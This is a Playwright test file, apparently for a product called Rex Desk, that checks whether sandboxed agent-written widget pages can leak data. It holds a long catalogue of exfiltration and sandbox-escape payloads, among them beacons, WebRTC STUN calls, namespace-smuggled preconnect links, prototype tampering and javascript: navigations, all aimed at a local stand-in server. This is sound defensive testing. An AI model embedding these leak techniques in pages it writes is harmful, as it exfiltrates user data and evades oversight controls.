import test from 'node:test';
import assert from 'node:assert/strict';
import { createSocket } from 'node:dgram';
import { createServer } from 'node:http';
import { chromium, webkit } from 'playwright';
import { widgetPage, WIDGET_RULES } from '../src/widget-page.js';
import { webkitTurn } from './webkit-turn.js';

// A widget is a page an agent wrote, maybe after reading something bad. It holds names of tasks and what agents do, so nothing in it
// may reach the outside. Every way we know is tried here, against a server that counts whoever knocks.
// Rex Desk lets in its own pages and one site outside; neither may be a way out for a widget.
const appRules = site => `default-src 'self'; script-src 'self' 'unsafe-inline'; frame-src 'self' ${site}; frame-ancestors 'self'`;
const listen = (server, ...where) => new Promise(done => { server.listen(...where, done); });

// Each one gets OUT (an address outside), HERE (a page of ours that is not locked), UDP (a port that hears a call being set up) and put(html).
const STAY = {
  'plain requests': `
    fetch(OUT + '/fetch').catch(() => {}); navigator.sendBeacon(OUT + '/beacon', 'x');
    const x = new XMLHttpRequest(); x.open('GET', OUT + '/xhr'); x.send();`,
  'open lines': `new EventSource(OUT + '/events'); new WebSocket(OUT.replace('http', 'ws') + '/socket');`,
  'pictures and sound': `
    new Image().src = OUT + '/image'; new Audio(OUT + '/audio').play().catch(() => {});
    const v = document.createElement('video'); v.src = OUT + '/video'; v.poster = OUT + '/poster'; document.body.append(v);`,
  styles: `
    const s = document.createElement('style');
    s.textContent = '@import url(' + OUT + '/import.css); @font-face{font-family:x;src:url(' + OUT + '/font.woff2)}'
      + 'body{font-family:x;background:url(' + OUT + '/back);filter:url(' + OUT + '/f.svg#a);cursor:url(' + OUT + '/c.cur),auto}';
    document.head.append(s); document.body.append('text');`,
  drawings: `
    put('<svg><image href="' + OUT + '/svg-image" width="9" height="9"></image><use href="' + OUT + '/use.svg#a"></use></svg>');
    put('<input type="image" src="' + OUT + '/input"><picture><source srcset="' + OUT + '/set"><img></picture>');`,
  'a link by name': `
    for (const rel of ['preconnect', 'dns-prefetch', 'prefetch', 'preload', 'stylesheet', 'icon', 'modulepreload', 'manifest']) {
      const l = document.createElement('link'); l.rel = rel; l.as = 'image'; l.href = OUT + '/' + rel; document.head.append(l);
    }`,
  'a link by its space': `
    const l = document.createElementNS('http://www.w3.org/1999/xhtml', 'x:link'); l.rel = 'preconnect'; l.href = OUT; document.head.append(l);`,
  'a link in a text': `
    put('<link rel="preconnect" href="' + OUT + '"><LINK rel=stylesheet href="' + OUT + '/text.css">');
    const t = document.createElement('template'); t.innerHTML = '<link rel=preconnect href=' + OUT + '>'; document.body.append(t.content);`,
  'a link in another document': `
    const text = '<r xmlns:x="http://www.w3.org/1999/xhtml"><x:link rel="preconnect" href="' + OUT + '"/></r>';
    document.body.append(document.importNode(new DOMParser().parseFromString(text, 'text/xml').documentElement, true));`,
  'a link behind an entity': `
    const link = "&#60;x:link xmlns:x='http://www.w3.org/1999/xhtml' rel='preconnect' href='" + OUT + "'/>";
    const d = new DOMParser().parseFromString('<!DOCTYPE r [<!ENTITY a "' + link + '">]><r>&a;</r>', 'text/xml');
    document.body.append(document.importNode(d.documentElement, true));`,
  'a link as a new document': `
    const l = document.implementation.createDocument('http://www.w3.org/1999/xhtml', 'link', null).documentElement;
    l.rel = 'preconnect'; l.href = OUT; document.body.append(l);`,
  'a link of its own kind': `
    class L extends HTMLLinkElement {} customElements.define('x-link', L, { extends: 'link' });
    const l = new L(); l.rel = 'preconnect'; l.href = OUT; document.head.append(l);`,
  'a link after breaking our checks': `
    const seen = [], tryIt = what => { try { what(); } catch {} };
    for (const name of ['call', 'apply', 'bind']) Function.prototype[name] = function () { seen.push(this); return this; };
    tryIt(() => { RegExp.prototype.exec = () => null; }); tryIt(() => { String.prototype.replace = function () { return this; }; });
    window.String = () => ''; Object.hasOwn = () => false;
    for (const make of [() => document.createElement('link'), ...seen.map(real => () => Reflect.apply(real, document, ['link']))])
      tryIt(() => { const l = make(); l.rel = 'preconnect'; l.href = OUT; document.head.append(l); });
    put('<link rel="preconnect" href="' + OUT + '">');`,
  'a frame': `const f = document.createElement('iframe'); f.src = OUT + '/frame'; document.body.append(f);`,
  'a frame in a text': `
    put('<iframe src="' + OUT + '/frame-text"></iframe><object data="' + OUT + '/object"></object><embed src="' + OUT + '/embed">');
    put('<iframe srcdoc="<script>new Image().src=\\'' + OUT + '/srcdoc\\'<\\/script>"></iframe>');`,
  'a script': `const s = document.createElement('script'); s.src = OUT + '/script.js'; document.body.append(s);`,
  'a script that is brought in': `import(OUT + '/import.js').catch(() => {});`,
  'a guess where one goes next': `
    const s = document.createElement('script'); s.type = 'speculationrules';
    s.textContent = JSON.stringify({ prefetch: [{ source: 'list', urls: [OUT + '/guess'], eagerness: 'immediate' }] }); document.body.append(s);`,
  'a helper': `new Worker(URL.createObjectURL(new Blob(['fetch("' + OUT + '/worker")'])));`,
  'a call': `
    const C = window.RTCPeerConnection || window.webkitRTCPeerConnection, c = new C({ iceServers: [{ urls: 'stun:127.0.0.1:' + UDP }] });
    c.createDataChannel('x'); c.createOffer().then(o => c.setLocalDescription(o));`,
  'a call from a frame': `
    put('<iframe></iframe>'); const w = document.querySelector('iframe').contentWindow;
    const c = new w.RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:' + UDP }] });
    c.createDataChannel('x'); c.createOffer().then(o => c.setLocalDescription(o));`,
  'another window': `window.open(OUT + '/window'); window.open(OUT + '/window-self', '_top');`,
  'a written page': `document.write('<link rel="preconnect" href="' + OUT + '"><img src="' + OUT + '/written">');`,
};
const LEAVE = {
  'going there': `location.href = OUT + '/go';`,
  'going to a page of ours': `location.href = HERE + '?secret';`,
  'taking its frame along': `parent.location.href = OUT + '/parent';`,
  'taking Rex Desk along': `top.location.href = OUT + '/top';`,
  'a form': `const f = document.createElement('form'); f.action = OUT + '/form'; document.body.append(f); f.submit();`,
  'a link that presses itself': `put('<a id="a" href="' + OUT + '/press" ping="' + OUT + '/ping">x</a>'); document.getElementById('a').click();`,
  'a page that sends on': `put('<meta http-equiv="refresh" content="0;url=' + OUT + '/refresh">');`,
  'a page made of data': `location.href = 'data:text/html,<img src="' + OUT + '/data">';`,
  'a page made of a blob': `location.href = URL.createObjectURL(new Blob(['<img src="' + OUT + '/blob">'], { type: 'text/html' }));`,
  'a page made by a script': `
    const call = "c=new RTCPeerConnection({iceServers:[{urls:\\\\'stun:127.0.0.1:" + UDP + "\\\\'}]});c.createDataChannel(1);"
      + "c.createOffer().then(o=>c.setLocalDescription(o))";
    location.href = "javascript:'<script>" + call + "</" + "script>'";`,
};
// In a page without our rules these do get through, or this test would prove nothing.
const WORKS = {
  'plain requests': ['/fetch', '/beacon', '/xhr', 'a line was opened'], 'pictures and sound': ['/image'], 'a frame': ['/frame'], 'a call': ['a call was set up'],
  'going there': ['/go'], 'going to a page of ours': ['/ours?secret'], 'taking Rex Desk along': ['/top'], 'a form': ['/form'], 'a link that presses itself': ['/press'],
};

const TRIES = { ...STAY, ...LEAVE }, NAMES = Object.keys(TRIES);
function pageOf(name, OUT, HERE, UDP) {
  const put = `const put = html => document.body.insertAdjacentHTML('beforeend', html);`;
  const code = `const OUT = ${JSON.stringify(OUT)}, HERE = ${JSON.stringify(HERE)}, UDP = ${UDP}; ${put}\n${TRIES[name]}`;
  return `<p>${name}</p><script>${code.replaceAll('</script', '<\\/script')}</script>`;
}
const DESK = `<!doctype html><script>window.heard = []; addEventListener('message', event => { if (event.data?.rex) heard.push(event.data); });</script>
  ${NAMES.map((_, n) => `<iframe sandbox="allow-scripts" src="/locked?n=${n}"></iframe>`).join('')}`;

async function world(t) {
  const knocks = [], phone = createSocket('udp4');
  const outside = createServer((request, response) => { knocks.push(request.url); response.setHeader('Access-Control-Allow-Origin', '*'); response.end('x'); });
  outside.on('connection', () => { knocks.push('a line was opened'); }); phone.on('message', () => { knocks.push('a call was set up'); });
  await listen(outside, 0, '127.0.0.1'); await new Promise(done => { phone.bind(0, '127.0.0.1', done); });
  const OUT = `http://127.0.0.1:${outside.address().port}`, UDP = phone.address().port, html = { 'Content-Type': 'text/html' };
  const inside = createServer((request, response) => {
    const HERE = `http://${request.headers.host}/ours`, url = new URL(request.url, 'http://inside'), page = pageOf(NAMES[Number(url.searchParams.get('n'))], OUT, HERE, UDP);
    if (url.pathname === '/ours') knocks.push(request.url);
    if (url.pathname === '/locked') { response.writeHead(200, WIDGET_RULES); return response.end(widgetPage({ page })); }
    if (url.pathname === '/open') { response.writeHead(200, html); return response.end(page); }
    response.writeHead(200, { ...html, 'Content-Security-Policy': appRules(OUT) }); return response.end(DESK);
  });
  await listen(inside, 0, '127.0.0.1');
  t.after(() => { phone.close(); for (const server of [outside, inside]) { server.closeAllConnections(); server.close(); } });
  return { knocks, address: `http://127.0.0.1:${inside.address().port}/` };
}
// A page that is on its way elsewhere may never be "loaded": then only the time counts.
async function visit(browser, address, ms) {
  const page = await browser.newPage(); await page.goto(address, { waitUntil: 'commit' });
  await page.waitForLoadState('load', { timeout: 20_000 }).catch(() => 'still loading'); await page.waitForTimeout(ms); return page;
}

for (const [name, engine] of [['Chromium', chromium], ['the iPhone\'s browser', webkit]]) {
  test(`${name}: a widget reaches nothing outside, whatever its page tries`, { timeout: 180_000 }, async t => {
    const { knocks, address } = await world(t), release = engine === webkit ? await webkitTurn() : null;
    const browser = await engine.launch(); t.after(async () => { await browser.close(); release?.(); });
    const page = await visit(browser, address, 4000);
    assert.deepEqual(knocks, []); assert.equal(page.url(), address, 'Rex Desk itself stays where it is');
    const heard = await page.evaluate(() => window.heard);
    assert.ok(heard.filter(item => item.kind === 'trouble').length >= NAMES.length / 2, 'and the agent hears why it does not work');
    if (engine !== chromium) return;
    for (const [way, seen] of Object.entries(WORKS)) {
      knocks.length = 0; const open = await visit(browser, `${address}open?n=${NAMES.indexOf(way)}`, 100), missing = () => seen.filter(knock => !knocks.some(one => one.startsWith(knock)));
      // A busy computer takes seconds to set up a call.
      for (const end = Date.now() + 15_000; missing().length && Date.now() < end;) await open.waitForTimeout(100);
      await open.close(); assert.deepEqual(missing(), [], `${way}: this works in an open page`);
    }
  });
}
